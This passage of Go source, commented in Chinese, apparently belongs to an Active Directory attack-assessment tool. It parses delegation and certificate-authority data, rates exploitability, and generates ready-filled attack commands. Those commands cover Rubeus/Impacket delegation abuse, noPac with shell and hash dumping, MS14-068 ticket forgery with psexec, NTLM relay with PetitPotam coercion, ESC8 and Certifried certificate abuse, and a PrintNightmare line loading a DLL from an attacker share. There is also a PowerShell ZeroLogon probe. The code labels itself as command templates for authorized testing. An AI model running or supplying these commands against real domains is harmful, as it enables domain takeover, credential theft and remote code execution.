			if res.ADCS != nil && res.ADCS.Detail != "" {
				ev = append(ev, res.ADCS.Detail)
			}
		case len(cas) > 0 && res.ADCS == nil:
			status, summary = "unknown", "企业 CA 存在，但未完成 Web Enrollment 探测"
			ev = append(ev, caNames(cas)...)
		case len(cas) > 0 && res.ADCS != nil && res.ADCS.Status == 0:
			status, summary = "unknown", "企业 CA 存在，但 Web Enrollment 探测不可达"
			ev = append(ev, res.ADCS.URL)
		case len(cas) > 0 && res.ADCS != nil && res.ADCS.WebEnrollment && !res.ADCS.NTLM:
			status, summary = "none", "Web Enrollment 可达，但未观察到 NTLM 挑战"
			ev = append(ev, res.ADCS.Detail)
		}
		out = append(out, TechniqueResult{
			ID: "esc8", Name: "ESC8 / PetitPotam", Status: status, Summary: summary, Evidence: ev,
			Reference: refUnlessNone(status, "https://github.com/ly4k/Certipy"),
		})
	}

	// Certifried
	{
		status, summary := "none", "企业 CA/MAQ/Machine 模板前置不完整"
		var ev []string
		switch {
		case !ldapOK:
			status, summary = "unknown", "LDAP 不可用，未取得 CA/Machine 模板"
			ev = append(ev, "委派/LDAP 查询无输出")
		case len(cas) > 0 && d.maq > 0 && machineTemplate != nil:
			status, summary = "possible", "CA + MAQ + Machine 模板满足，DC 补丁待确认"
			ev = append(ev, caNames(cas)...)
			ev = append(ev, "MAQ="+strconv.Itoa(d.maq), "Machine 模板="+machineTemplate.Name)
		case len(cas) > 0 && d.maq > 0 && !templatesRead:
			status, summary = "unknown", "CA 与 MAQ 满足，但未读到证书模板列表"
			ev = append(ev, caNames(cas)...)
		case len(cas) > 0 && d.maq <= 0:
			status, summary = "none", "MAQ=0，无法创建机器账户"
		case len(cas) > 0 && machineTemplate == nil:
			status, summary = "none", "未发现已发布的 Machine 模板"
			ev = append(ev, caNames(cas)...)
		}
		out = append(out, TechniqueResult{
			ID: "certifried", Name: "Certifried (CVE-2022-26923)", Status: status, Summary: summary, Evidence: ev,
			Reference: refUnlessNone(status, "https://github.com/ly4k/Certipy"),
		})
	}
	return out
}

func refUnlessNone(status, ref string) string {
	if status == "none" {
		return ""
	}
	return ref
}

func findingEvidence(findings []VulnFinding, ids ...string) []string {
	want := map[string]bool{}
	for _, id := range ids {
		want[id] = true
	}
	var out []string
	for _, f := range findings {
		if want[f.ID] {
			out = append(out, f.Title+"："+f.Detail)
		}
	}
	return out
}

func relayEvidence(res DomainAttackAssessment, smbSigningOff, ldapSigningOff, channelBindingWeak bool) []string {
	var out []string
	if smbSigningOff {
		out = append(out, "SMB 服务端未强制签名")
	}
	if ldapSigningOff {
		out = append(out, "DC LDAP 未强制签名")
	}
	if channelBindingWeak {
		out = append(out, "DC LDAP 未强制 Channel Binding")
	}
	out = append(out, findingEvidence(res.Findings, "EXCH-NTLM", "ESC8")...)
	if res.ADCS != nil && res.ADCS.Detail != "" && res.ADCS.NTLM {
		out = append(out, "ADCS: "+res.ADCS.Detail)
	}
	if len(out) == 0 {
		out = append(out, "未发现新的中继落点")
	}
	return out
}

type handoffEnv struct {
	domain      string
	dcName      string
	dcFQDN      string
	dcIP        string
	caName      string
	caHost      string
	caBase      string
	caEnroll    string
	exchangeURL string
}

func newHandoffEnv(res DomainAttackAssessment, d delegationSurface, cas []caInfo) handoffEnv {
	env := handoffEnv{
		domain:      valueOr(res.Domain, "<DOMAIN>"),
		dcIP:        "<DC-IP>",
		caName:      "<CA-NAME>",
		caHost:      "<CA-HOST>",
		caBase:      "https://<CA-HOST>",
		caEnroll:    "https://<CA-HOST>/certsrv/certfnsh.asp",
		exchangeURL: "<EXCHANGE-URL>",
	}
	if dc, ok := firstDC(d.dcs); ok {
		env.dcName = strings.TrimSuffix(dc.name, "$")
		env.dcFQDN = dc.dns
		if env.dcFQDN == "" && res.Domain != "" {
			env.dcFQDN = env.dcName + "." + res.Domain
		}
		env.dcIP = valueOr(dc.ip, "<DC-IP>")
	}
	if env.dcName == "" && res.ZeroLogon != nil {
		env.dcName = strings.TrimSuffix(res.ZeroLogon.DC, "$")
		if env.dcName != "" && env.dcFQDN == "" && res.Domain != "" {
			env.dcFQDN = env.dcName + "." + res.Domain
		}
	}
	env.dcName = valueOr(env.dcName, "<DC-NETBIOS>")
	env.dcFQDN = valueOr(env.dcFQDN, "<DC-FQDN>")
	for _, ca := range cas {
		if ca.name != "" && env.caName == "<CA-NAME>" {
			env.caName = ca.name
		}
		if ca.host != "" && env.caHost == "<CA-HOST>" {
			env.caHost = ca.host
			env.caBase = "https://" + ca.host
			env.caEnroll = "https://" + ca.host + "/certsrv/certfnsh.asp"
		}
	}
	if res.ADCS != nil && res.ADCS.URL != "" {
		env.caBase = certBaseURL(res.ADCS.URL)
		env.caEnroll = env.caBase + "/certsrv/certfnsh.asp"
	}
	if res.Discovery != nil {
		if res.Discovery.ExchangeURL != "" {
			env.exchangeURL = res.Discovery.ExchangeURL
		}
		if env.caName == "<CA-NAME>" {
			for _, ca := range res.Discovery.CAs {
				if ca.Name != "" {
					env.caName = ca.Name
					break
				}
			}
		}
		if env.caHost == "<CA-HOST>" {
			for _, ca := range res.Discovery.CAs {
				if ca.Host != "" {
					env.caHost = ca.Host
					env.caBase = certBaseURL(ca.URL)
					env.caEnroll = env.caBase + "/certsrv/certfnsh.asp"
					break
				}
			}
		}
	}
	return env
}

func (e handoffEnv) credential() string {
	return e.domain + "/<USER>:<PASSWORD>"
}

func (e handoffEnv) withDC(dc dcInfo) handoffEnv {
	if dc.name != "" {
		e.dcName = strings.TrimSuffix(dc.name, "$")
	}
	if dc.dns != "" {
		e.dcFQDN = dc.dns
	} else if e.domain != "<DOMAIN>" && e.dcName != "<DC-NETBIOS>" {
		e.dcFQDN = e.dcName + "." + e.domain
	}
	if dc.ip != "" {
		e.dcIP = dc.ip
	}
	return e
}

func matchingDC(dcs []dcInfo, match func(dcInfo) bool) (dcInfo, bool) {
	for _, dc := range dcs {
		if dc.name != "" && match(dc) {
			return dc, true
		}
	}
	return dcInfo{}, false
}

// buildHandoffs 只按发现结果生成命令模板；不判断凭据、不执行。
func buildHandoffs(res DomainAttackAssessment, d delegationSurface, cas []caInfo, esc8, smbSigningOff, ldapSigningOff, channelBindingWeak bool) []AttackHandoff {
	var out []AttackHandoff
	env := newHandoffEnv(res, d, cas)
	ms14Env := env
	if dc, ok := matchingDC(d.dcs, func(dc dcInfo) bool {
		return isMS14068RiskBuild(dcBuild(dc))
	}); ok {
		ms14Env = env.withDC(dc)
	}
	noPacEnv := env
	if dc, ok := matchingDC(d.dcs, func(dc dcInfo) bool {
		return isServerVersionBuild(dcBuild(dc))
	}); ok {
		noPacEnv = env.withDC(dc)
	}
	zeroEnv := env
	if res.ZeroLogon != nil && res.ZeroLogon.DC != "" {
		probed := strings.TrimSuffix(res.ZeroLogon.DC, "$")
		if dc, ok := matchingDC(d.dcs, func(dc dcInfo) bool {
			return strings.EqualFold(strings.TrimSuffix(dc.name, "$"), probed)
		}); ok {
			zeroEnv = env.withDC(dc)
		} else {
			zeroEnv.dcName = probed
			if zeroEnv.dcFQDN == "<DC-FQDN>" && zeroEnv.domain != "<DOMAIN>" {
				zeroEnv.dcFQDN = probed + "." + zeroEnv.domain
			}
		}
	}

	if len(d.unconstrained) > 0 {
		out = append(out, AttackHandoff{
			Technique: "unconstrained-delegation (" + joinLimit(d.unconstrained, 3) + ")",
			Tool:      "GhostPack/Rubeus + topotam/PetitPotam",
			Reference: "https://github.com/GhostPack/Rubeus",
			Commands: []string{
				"Rubeus.exe monitor /interval:5 /nowrap",
				"python3 PetitPotam.py <LISTENER-IP> <TARGET-IP>",
				"Rubeus.exe ptt /ticket:<BASE64-TGT>",
			},
			Preconditions: []string{"可触发目标出站认证（PetitPotam/PrinterBug）", "监听端与目标网络可达"},
			Risk:          "会捕获 TGT；仅在授权环境执行并妥善保管票据",
		})
	}
	if len(d.constrained) > 0 || len(d.protocolTransition) > 0 {
		principal := "<SVC>"
		spn := "<SPN>"
		if len(d.constrained) > 0 {
			if i := strings.Index(d.constrained[0], " -> "); i > 0 {
				principal = strings.TrimSpace(d.constrained[0][:i])
				spn = strings.TrimSpace(d.constrained[0][i+4:])
				if j := strings.IndexByte(spn, ','); j > 0 {
					spn = spn[:j]
				}
			}
		} else if len(d.protocolTransition) > 0 {
			principal = d.protocolTransition[0]
		}
		out = append(out, AttackHandoff{
			Technique: "constrained/protocol-transition (" + joinLimit(append(append([]string{}, d.constrained...), d.protocolTransition...), 3) + ")",
			Tool:      "Rubeus s4u / Impacket getST.py",
			Reference: "https://github.com/fortra/impacket",
			Commands: []string{
				"Rubeus.exe s4u /user:" + principal + " /rc4:<NTLM-HASH> /impersonateuser:Administrator /msdsspn:" + spn + " /altservice:cifs,host /ptt",
				"python3 getST.py -spn " + spn + " -impersonate Administrator -hashes :<NTLM-HASH> -dc-ip " + env.dcIP + " '" + env.domain + "/" + principal + "'",
			},
			Preconditions: []string{"持有约束委派/协议转换账号的密码或 NTLM 哈希", "目标 SPN 在 msDS-AllowedToDelegateTo 中"},
			Risk:          "以高权身份获取服务票据；属攻击动作，需授权",
		})
	}
	if len(d.rbcd) > 0 {
		target := strings.TrimSuffix(d.rbcd[0], "$")
		cmds := []string{}
		if d.maq > 0 {
			cmds = append(cmds, "python3 addcomputer.py -method SAMR -computer-name '<FAKE$>' -computer-pass '<MACHINE-PASS>' -dc-ip "+env.dcIP+" '"+env.credential()+"'")
		}
		cmds = append(cmds,
			"python3 rbcd.py -action write -delegate-from '<FAKE$>' -delegate-to '"+d.rbcd[0]+"' -dc-ip "+env.dcIP+" '"+env.credential()+"'",
			"python3 getST.py -spn cifs/"+target+" -impersonate Administrator -dc-ip "+env.dcIP+" '"+env.domain+"/<FAKE$>:<MACHINE-PASS>'",
		)
		out = append(out, AttackHandoff{
			Technique:     "rbcd (" + joinLimit(d.rbcd, 3) + ")",
			Tool:          "Impacket addcomputer/rbcd/getST",
			Reference:     "https://github.com/fortra/impacket",
			Commands:      cmds,
			Preconditions: []string{"当前账号对目标对象有写权限", "可创建或控制一个机器账户"},
			Risk:          "会修改 AD 对象属性；事后需清理 msDS-AllowedToActOnBehalfOfOtherIdentity",
		})
	}
	if d.maq > 0 && (len(noPacAffectedDCs(d.dcs)) > 0 || len(d.dcs) == 0) {
		out = append(out, AttackHandoff{
			Technique: "NoPac (CVE-2021-42287/42278)",
			Tool:      "Ridter/noPac (noPac.py)",
			Reference: "https://github.com/Ridter/noPac",
			Commands: []string{
				"python3 noPac.py '" + noPacEnv.credential() + "' -dc-ip " + noPacEnv.dcIP + " -dc-host " + noPacEnv.dcName + " -impersonate Administrator -use-ldap -shell",
				"python3 noPac.py '" + noPacEnv.credential() + "' -dc-ip " + noPacEnv.dcIP + " -dc-host " + noPacEnv.dcName + " -impersonate Administrator -use-ldap -dump",
			},
			Preconditions: []string{"DC 未安装 KB5008380/KB5008602", "MAQ > 0（普通域用户可创建机器账户）"},
			Risk:          "创建机器账户并请求高权票据；会产生目录与 Kerberos 日志，测试后删除机器账户",
		})
	}
	if hasFinding(res.Findings, "MS14-068") || hasFinding(res.Findings, "MS14-068-DC") {
		out = append(out, AttackHandoff{
			Technique: "MS14-068",
			Tool:      "Impacket goldenPac.py",
			Reference: "https://github.com/fortra/impacket",
			Commands: []string{
				"python3 goldenPac.py -dc-ip " + ms14Env.dcIP + " -target-ip " + ms14Env.dcIP + " -w ms14068.ccache '" + ms14Env.credential() + "@" + ms14Env.dcFQDN + "' None",
				"export KRB5CCNAME=\"$PWD/ms14068.ccache\"",
				"python3 psexec.py -k -no-pass '" + ms14Env.dcFQDN + "'",
			},
			Preconditions: []string{"DC 未安装 KB3011780（通常为 Server 2012 R2 及更早）", "持有任意域用户凭据"},
			Risk:          "伪造高权 Kerberos 票据；会产生异常票据日志，仅在授权环境使用",
		})
	}
	if res.ZeroLogon != nil && res.ZeroLogon.Status != "patched" {
		out = append(out, AttackHandoff{
			Technique:     "ZeroLogon (CVE-2020-1472) 验证",
			Tool:          "SecuraBV/CVE-2020-1472 zerologon_tester.py",
			Reference:     "https://github.com/SecuraBV/CVE-2020-1472",
			Commands:      []string{"python3 zerologon_tester.py " + zeroEnv.dcName + " " + zeroEnv.dcIP},
			Preconditions: []string{"仅验证 Netlogon 握手；不调用密码重置接口", "DC 名称必须是 NetBIOS 计算机名"},
			Risk:          "测试脚本只验证漏洞；利用会重置 DC 机器账户口令并可能导致域控不可用，本工具不提供利用代码",
		})
	}
	if hasFinding(res.Findings, "PRINTNIGHTMARE") || hasFinding(res.Findings, "POINT-AND-PRINT") {
		out = append(out, AttackHandoff{
			Technique: "PrintNightmare (CVE-2021-1675/CVE-2021-34527)",
			Tool:      "cube0x0/CVE-2021-1675",
			Reference: "https://github.com/cube0x0/CVE-2021-1675",
			Commands: []string{
				"python3 rpcdump.py @<TARGET-IP> | grep -E 'MS-RPRN|MS-PAR'",
				"python3 CVE-2021-1675.py '" + env.domain + "/<USER>:<PASSWORD>@<TARGET-IP>' '\\\\<ATTACKER-IP>\\share\\evil.dll'",
			},
			Preconditions: []string{"Spooler 运行且目标未安装相关补丁", "目标允许打印 RPC，攻击者侧可托管 DLL/共享"},
			Risk:          "本质是 RCE + 目标端 DLL 投递；本工具不提供载荷与执行，需自行准备授权测试 DLL",
		})
	}
	if smbSigningOff || ldapSigningOff || channelBindingWeak || hasFinding(res.Findings, "EXCH-NTLM") {
		out = append(out, AttackHandoff{
			Technique: "CVE-2019-1040 (Drop the MIC)",
			Tool:      "Impacket ntlmrelayx + topotam/PetitPotam",
			Reference: "https://github.com/fortra/impacket",
			Commands: []string{
				"python3 ntlmrelayx.py -t ldap://" + env.dcFQDN + " -smb2support --remove-mic --delegate-access",
				"python3 PetitPotam.py <LISTENER-IP> " + env.dcIP,
			},
			Preconditions: []string{"DC 未打 2019-06 补丁", "可触发 NTLM 认证", "LDAP/LDAPS 未强制签名/Channel Binding"},
			Risk:          "绕过 MIC 并向 LDAP 中继认证；监听端需在操作机/第三台机器（目标 IIS 的 445/80 通常被占用），不纳入一键执行",
		})
	}
	if smbSigningOff || ldapSigningOff || channelBindingWeak || hasFinding(res.Findings, "EXCH-NTLM") {
		out = append(out, AttackHandoff{
			Technique: "NTLM Relay",
			Tool:      "LGANDX/Responder + Impacket ntlmrelayx",
			Reference: "https://github.com/lgandx/Responder",
			Commands: []string{
				"sudo responder -I <IFACE> -wv",
				"python3 ntlmrelayx.py -tf targets.txt -smb2support",
				"python3 PetitPotam.py <LISTENER-IP> " + env.dcIP,
			},
			Preconditions: []string{"可触发 NTLM 认证（PetitPotam/PrinterBug/Responder）", "SMB/LDAP/HTTP 目标未强制签名或 EPA"},
			Risk:          "中继需操作机/第三台机器入站监听（目标侧 445/80 通常被占用）；本工具只生成命令，不纳入一键执行",
		})
	}
	if esc8 {
		out = append(out, AttackHandoff{
			Technique: "ESC8 (ADCS relay / PetitPotam)",
			Tool:      "ly4k/Certipy + topotam/PetitPotam",
			Reference: "https://github.com/ly4k/Certipy",
			Commands: []string{
				"certipy relay -target " + env.caBase + " -template DomainController",
				"python3 PetitPotam.py <LISTENER-IP> " + env.dcIP,
				"certipy auth -pfx dc.pfx -dc-ip " + env.dcIP,
				"# 备选：python3 ntlmrelayx.py -t " + env.caEnroll + " -smb2support --adcs --template DomainController",
			},
			Preconditions: []string{"Web Enrollment 可达且接受 NTLM", "可触发 DC 出站认证", "攻击者侧可起中继监听"},
			Risk:          "可获取 DC 证书并 Kerberos 认证；监听端需在操作机/第三台机器，目标 IIS 上通常无法绑定 445/80；不纳入一键执行",
		})
	}
	if len(cas) > 0 && res.MAQ > 0 && res.MachineTemplate != nil {
		out = append(out, AttackHandoff{
			Technique: "Certifried (CVE-2022-26923)",
			Tool:      "ly4k/Certipy",
			Reference: "https://github.com/ly4k/Certipy",
			Commands: []string{
				"certipy account create -u '<USER>@" + env.domain + "' -p '<PASSWORD>' -dc-ip " + env.dcIP + " -user '<FAKE$>' -pass '<MACHINE-PASS>' -dns '" + env.dcFQDN + "'",
				"certipy req -u '<FAKE$>@" + env.domain + "' -p '<MACHINE-PASS>' -dc-ip " + env.dcIP + " -ca '" + env.caName + "' -template Machine",
				"certipy auth -pfx '<FAKE$>.pfx' -dc-ip " + env.dcIP,
			},
			Preconditions: []string{"MAQ > 0", "DC 未安装 2022-05 补丁", "CA 已发布 Machine 模板并允许 Domain Computers 注册"},
			Risk:          "创建机器账户并签发 DC 证书；事后需清理账户与证书",
		})
	}
	if len(cas) > 0 {
		out = append(out, AttackHandoff{
			Technique: "ESC1/2/3/4/5/7 ACL 复核",
			Tool:      "ly4k/Certipy find",
			Reference: "https://github.com/ly4k/Certipy",
			Commands: []string{
				"certipy find -u '<USER>@" + env.domain + "' -p '<PASSWORD>' -dc-ip " + env.dcIP + " -vulnerable -stdout",
			},
			Preconditions: []string{"持有任意域用户凭据", "可访问 CA/LDAP"},
			Risk:          "只读枚举；确认模板/CA 对象 ACL 是否可被低权用户修改",
		})
	}
	return out
}

type delegationSurface struct {
	maq                int
	domain             string
	domainSID          string
	level              int
	dcs                []dcInfo
	unconstrained      []string
	constrained        []string
	protocolTransition []string
	rbcd               []string
	dcUnconstrained    int
}

type dcInfo struct {
	name    string
	dns     string
	os      string
	version string
	ip      string
}

func parseDelegationSurface(out string) delegationSurface {
	var d delegationSurface
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		fields := map[string]string{}
		for _, kv := range strings.Split(line, ";") {
			if i := strings.IndexByte(kv, '='); i > 0 {
				fields[strings.TrimSpace(kv[:i])] = strings.TrimSpace(kv[i+1:])
			}
		}
		if strings.HasPrefix(line, "MAQ=") {
			d.maq = atoiOrZero(fields["MAQ"])
			d.domain = fields["DOMAIN"]
			d.domainSID = fields["DOMAIN_SID"]
			d.level = atoiOrZero(fields["LEVEL"])
			continue
		}
		name := fields["NAME"]
		if name == "" {
			continue
		}
		serverTrust := fields["SERVER_TRUST"] == "1"
		if serverTrust {
			d.dcs = append(d.dcs, dcInfo{
				name: name, dns: fields["DNS"], os: fields["OS"], version: fields["VERSION"],
			})
		}
		if fields["UNCONSTRAINED"] == "1" {
			if serverTrust {
				d.dcUnconstrained++
			} else {
				d.unconstrained = append(d.unconstrained, name)
			}
		}
		if fields["PROTOCOL_TRANSITION"] == "1" {
			d.protocolTransition = append(d.protocolTransition, name)
		}
		if fields["DELEGATE_TO"] != "" {
			d.constrained = append(d.constrained, name+" -> "+fields["DELEGATE_TO"])
		}
		if fields["RBCD"] == "SET" {
			d.rbcd = append(d.rbcd, name)
		}
	}
	return d
}

type caInfo struct {
	name      string
	host      string
	flags     string
	templates []string
}

type caTemplate struct {
	name            string
	nameFlag        string
	enrollFlag      string
	raSignature     string
	schema          string
	eku             string
	suppliesSubject bool
}

func parseEnterpriseCA(out string) ([]caInfo, []caTemplate) {
	var cas []caInfo
	var templates []caTemplate
	seen := map[string]bool{}
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		fields := map[string]string{}
		for _, kv := range strings.Split(line, ";") {
			if i := strings.IndexByte(kv, '='); i > 0 {
				fields[strings.TrimSpace(kv[:i])] = strings.TrimSpace(kv[i+1:])
			}
		}
		switch {
		case strings.HasPrefix(line, "CA="):
			name := strings.TrimSpace(fields["CA"])
			var tplNames []string
			for _, t := range strings.Split(fields["TEMPLATES"], ",") {
				if t = strings.TrimSpace(t); t != "" {
					tplNames = append(tplNames, t)
				}
			}
			hosts := []string{}
			for _, h := range strings.Split(fields["HOST"], ",") {
				if h = strings.TrimSuffix(strings.TrimSpace(h), "."); h != "" {
					hosts = append(hosts, h)
				}
			}
			if len(hosts) == 0 {
				hosts = append(hosts, "")
			}
			for _, h := range hosts {
				key := strings.ToLower(name + "|" + h)
				if seen[key] {
					continue
				}
				seen[key] = true
				cas = append(cas, caInfo{name: name, host: h, flags: strings.TrimSpace(fields["FLAGS"]), templates: tplNames})
			}
		case strings.HasPrefix(line, "TEMPLATE="):
			name := strings.TrimSpace(fields["TEMPLATE"])
			if name == "" {
				continue
			}
			flag := strings.TrimSpace(fields["NAME_FLAG"])
			bit, _ := strconv.Atoi(flag)
			eku := strings.TrimSpace(fields["EKU"] + "," + fields["APP_POLICY"])
			templates = append(templates, caTemplate{
				name: name, nameFlag: flag, enrollFlag: fields["ENROLL_FLAG"],
				raSignature: fields["RA_SIGNATURE"], schema: fields["SCHEMA"], eku: eku,
				suppliesSubject: bit&1 != 0,
			})
		}
	}
	return cas, templates
}

func publishedTemplateSet(cas []caInfo) map[string]bool {
	out := map[string]bool{}
	for _, ca := range cas {
		for _, t := range ca.templates {
			out[strings.ToLower(strings.TrimSpace(t))] = true
		}
	}
	return out
}

func filterPublishedTemplates(templates []caTemplate, published map[string]bool) []caTemplate {
	if len(published) == 0 {
		return templates
	}
	out := make([]caTemplate, 0, len(templates))
	for _, t := range templates {
		if published[strings.ToLower(t.name)] {
			out = append(out, t)
		}
	}
	return out
}

func findMachineTemplate(templates []caTemplate) *CertificateTemplate {
	for _, t := range templates {
		if strings.EqualFold(strings.TrimSpace(t.name), "Machine") {
			return &CertificateTemplate{
				Name: t.name, NameFlag: t.nameFlag, EnrollFlag: t.enrollFlag,
				RASignature: t.raSignature, Schema: t.schema, EKU: t.eku,
			}
		}
	}
	return nil
}

func caInfos(cas []caInfo) []CertificateAuthority {
	out := make([]CertificateAuthority, 0, len(cas))
	for _, ca := range cas {
		out = append(out, CertificateAuthority{Name: ca.name, Host: ca.host})
	}
	return out
}

func caHosts(cas []caInfo) []string {
	var hosts []string
	seen := map[string]bool{}
	for _, ca := range cas {
		if ca.host != "" && !seen[ca.host] {
			seen[ca.host] = true
			hosts = append(hosts, ca.host)
		}
	}
	return hosts
}

func caNames(cas []caInfo) []string {
	var names []string
	seen := map[string]bool{}
	for _, ca := range cas {
		if ca.name != "" && !seen[ca.name] {
			seen[ca.name] = true
			names = append(names, ca.name)
		}
	}
	return names
}

func flagHas(raw string, bit int64) bool {
	n, _ := strconv.ParseInt(strings.TrimSpace(raw), 10, 64)
	return n&bit != 0
}

func atoiOrZero(s string) int {
	n, _ := strconv.Atoi(strings.TrimSpace(s))
	return n
}

func removeFinding(list []VulnFinding, id string) []VulnFinding {
	out := list[:0]
	for _, f := range list {
		if f.ID != id {
			out = append(out, f)
		}
	}
	return out
}

func hasFinding(list []VulnFinding, id string) bool {
	for _, f := range list {
		if f.ID == id {
			return true
		}
	}
	return false
}

// localDomainInfo 一次命令同时取域和登录服务器；LOGONSERVER 为空时
// 不再发 ZeroLogon 握手，减少无意义请求。
func localDomainInfo(ctx context.Context, run Runner) (domain, logonServer string) {
	out := clean(run(ctx, `echo USERDNSDOMAIN=%USERDNSDOMAIN% & echo LOGONSERVER=%LOGONSERVER%`))
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimSpace(line)
		switch {
		case strings.HasPrefix(line, "USERDNSDOMAIN="):
			v := strings.TrimSpace(strings.TrimPrefix(line, "USERDNSDOMAIN="))
			if v != "" && !strings.Contains(v, "%") {
				domain = v
			}
		case strings.HasPrefix(line, "LOGONSERVER="):
			v := strings.TrimSpace(strings.TrimPrefix(line, "LOGONSERVER="))
			v = strings.TrimLeft(v, `\`)
			if v != "" && !strings.Contains(v, "%") {
				logonServer = v
			}
		}
	}
	return domain, logonServer
}

func joinLimit(list []string, n int) string {
	if len(list) > n {
		return strings.Join(list[:n], ", ") + " …(+" + strconv.Itoa(len(list)-n) + ")"
	}
	return strings.Join(list, ", ")
}

func dcDelegNote(dcCount int) string {
	if dcCount == 0 {
		return ""
	}
	return "（另有 " + strconv.Itoa(dcCount) + " 台域控默认具备非约束委派，未计入）"
}

func valueOr(s, fallback string) string {
	if strings.TrimSpace(s) != "" {
		return strings.TrimSpace(s)
	}
	return fallback
}

func firstDC(dcs []dcInfo) (dcInfo, bool) {
	for _, dc := range dcs {
		if dc.name != "" {
			return dc, true
		}
	}
	return dcInfo{}, false
}

func lookupDCIP(ips map[string]string, dc dcInfo) string {
	if dc.ip != "" {
		return dc.ip
	}
	if len(ips) == 0 {
		return ""
	}
	candidates := []string{dc.dns, dc.name, strings.TrimSuffix(dc.name, "$")}
	for _, key := range candidates {
		key = strings.TrimSpace(strings.TrimSuffix(key, "."))
		if key == "" {
			continue
		}
		if ip := ips[key]; ip != "" {
			return ip
		}
		if ip := ips[strings.ToLower(key)]; ip != "" {
			return ip
		}
	}
	return ""
}

var reDCBuild = regexp.MustCompile(`\((\d{4,5})\)`)

func dcBuild(dc dcInfo) int {
	if m := reDCBuild.FindStringSubmatch(dc.version); len(m) == 2 {
		if n, err := strconv.Atoi(m[1]); err == nil && n > 0 {
			return n
		}
	}
	lower := strings.ToLower(dc.os + " " + dc.version)
	switch {
	case strings.Contains(lower, "2022"):
		return 20348
	case strings.Contains(lower, "2019"):
		return 17763
	case strings.Contains(lower, "2016"):
		return 14393
	case strings.Contains(lower, "2012 r2"):
		return 9600
	case strings.Contains(lower, "2012"):
		return 9200
	case strings.Contains(lower, "2008 r2"):
		return 7601
	case strings.Contains(lower, "2008"):
		return 6002
	case strings.Contains(lower, "2003"):
		return 3790
	}
	return 0
}

func ms14068DCs(dcs []dcInfo) []dcInfo {
	var out []dcInfo
	for _, dc := range dcs {
		if isMS14068RiskBuild(dcBuild(dc)) {
			out = append(out, dc)
		}
	}
	return out
}

func noPacAffectedDCs(dcs []dcInfo) []dcInfo {
	var out []dcInfo
	for _, dc := range dcs {
		if isServerVersionBuild(dcBuild(dc)) {
			out = append(out, dc)
		}
	}
	return out
}

func dcListDetail(dcs []dcInfo) string {
	parts := make([]string, 0, len(dcs))
	for _, dc := range dcs {
		label := dc.name
		if dc.os != "" {
			label += "(" + dc.os
			if dc.version != "" {
				label += ", " + dc.version
			}
			label += ")"
		}
		parts = append(parts, label)
	}
	return strings.Join(parts, "; ")
}

func urlHost(rawURL string) string {
	s := strings.TrimSpace(rawURL)
	if i := strings.Index(s, "://"); i >= 0 {
		s = s[i+3:]
	}
	if i := strings.IndexByte(s, '/'); i >= 0 {
		s = s[:i]
	}
	return s
}

// certBaseURL 把 https://host/certsrv/ 归一化成 https://host，
// Certipy relay / ntlmrelayx 会自行追加 /certsrv/certfnsh.asp。
func certBaseURL(rawURL string) string {
	s := strings.TrimRight(strings.TrimSpace(rawURL), "/")
	s = strings.TrimSuffix(s, "/certsrv")
	return strings.TrimRight(s, "/")
}

// zeroLogonProbeScript 只执行 NetrServerReqChallenge + NetrServerAuthenticate3，
// 绝不调用 NetrServerPasswordSet2（不重置口令）。
const zeroLogonProbeScript = `
$ErrorActionPreference='Stop'
try {
  $src=@'
using System;
using System.Runtime.InteropServices;
public class AspZeroLogon {
  [DllImport("netapi32.dll", CharSet = CharSet.Unicode)]
  public static extern uint I_NetServerReqChallenge(string server, string computer, [In] byte[] clientChallenge, [Out] byte[] serverChallenge);
  [DllImport("netapi32.dll", CharSet = CharSet.Unicode)]
  public static extern uint I_NetServerAuthenticate3(string server, string account, int accountType, string computer, [In] byte[] clientChallenge, [In] byte[] serverChallenge, [Out] byte[] clientCredential, ref uint negotiateFlags, ref uint revision);
}
'@
  Add-Type -TypeDefinition $src
  $dc=$env:LOGONSERVER
  if(-not $dc){ Write-Output 'ZL|unavailable|0|no-logon-server'; exit }
  $dc=$dc.TrimStart('\')
  $acct=($dc.Split('.')[0]).ToUpper()+'$'
  $cc=New-Object byte[] 8
  $sc=New-Object byte[] 8
  $r1=[AspZeroLogon]::I_NetServerReqChallenge($dc,$acct,$cc,$sc)
  if($r1 -ne 0){ Write-Output ('ZL|unknown|'+$r1+'|'+$dc); exit }
  $cred=New-Object byte[] 8
  $flags=[uint32]0x212fffff
  $rev=[uint32]0
  $r2=[AspZeroLogon]::I_NetServerAuthenticate3($dc,$acct,2,$acct,$cc,$sc,$cred,[ref]$flags,[ref]$rev)
  if($r2 -eq 0){ Write-Output ('ZL|vulnerable|0|'+$dc) }
  elseif(($r2 -eq 3221225506) -or ($r2 -eq 3221225581)){ Write-Output ('ZL|patched|'+$r2+'|'+$dc) }
  else { Write-Output ('ZL|unknown|'+$r2+'|'+$dc) }
} catch {
  Write-Output ('ZL|unknown|0|'+$_.Exception.Message)
}
`

// ZeroLogonProbe 对登录服务器做零凭据 Netlogon 握手验证（非破坏性）。
func ZeroLogonProbe(ctx context.Context, run Runner) (ZeroLogonResult, []string) {
	res := ZeroLogonResult{Status: "unknown"}
	if run == nil {
		return res, []string{"执行通道不可用"}
	}
	out := clean(run(ctx, powershellCmd(zeroLogonProbeScript)))
	found := false
	for _, line := range strings.Split(out, "\n") {
		line = strings.TrimSpace(line)
		if !strings.HasPrefix(line, "ZL|") {
			continue
		}
		parts := strings.SplitN(strings.TrimPrefix(line, "ZL|"), "|", 3)
		if len(parts) < 2 {
			continue
		}
		found = true
		res.Status = strings.TrimSpace(parts[0])
		code, _ := strconv.ParseUint(strings.TrimSpace(parts[1]), 10, 32)
		res.Code = uint32(code)
		if len(parts) == 3 {
			if res.Status == "unknown" || res.Status == "unavailable" {
				res.Detail = strings.TrimSpace(parts[2])
			} else {
				res.DC = strings.TrimSpace(parts[2])
			}
		}
	}
	var warns []string
	if !found {
		res.Status = "unavailable"
		warns = append(warns, "ZeroLogon 验证无输出：可能非域环境、PowerShell 被限制或 Add-Type 不可用")
	} else if res.Status == "unknown" {
		warns = append(warns, "ZeroLogon 验证结果不确定: "+res.Detail)
	}
	return res, warns
}
